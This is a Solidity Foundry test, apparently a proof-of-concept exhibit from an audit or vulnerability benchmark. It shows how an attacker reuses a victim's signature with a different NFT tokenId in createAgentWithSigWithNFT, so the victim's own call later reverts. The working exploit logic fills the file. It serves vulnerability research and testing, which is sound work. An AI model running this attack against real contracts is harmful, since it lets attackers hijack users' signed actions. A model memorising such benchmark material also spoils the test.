// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L06_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private signer;
    address private attacker;

    bytes32 private constant PROJ = bytes32(uint256(0x1234));
    string private constant PROPOSAL = "proposal";
    string private constant URL = "https://example.com";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        signer = vm.addr(0xA11CE);
        attacker = address(0xBEEF);

        nft.mint(signer, 1);
        nft.mint(signer, 2);
    }

    function _signature() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJ, PROPOSAL, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setup();
        bytes memory sig = _signature();

        // Attacker uses the victim's signature with tokenId 2 instead of the intended tokenId 1.
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(PROJ, PROPOSAL, address(0), URL, sig, 2);

        // The attacker's chosen tokenId was consumed.
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "tokenId 2 not consumed");
        // The victim's intended tokenId remains unused.
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 0, "tokenId 1 consumed");

        // The victim's intended call with the same signature and tokenId 1 now reverts.
        vm.expectRevert("projectId already exists");
        vm.prank(signer);
        blueprint.createAgentWithSigWithNFT(PROJ, PROPOSAL, address(0), URL, sig, 1);
    }
}
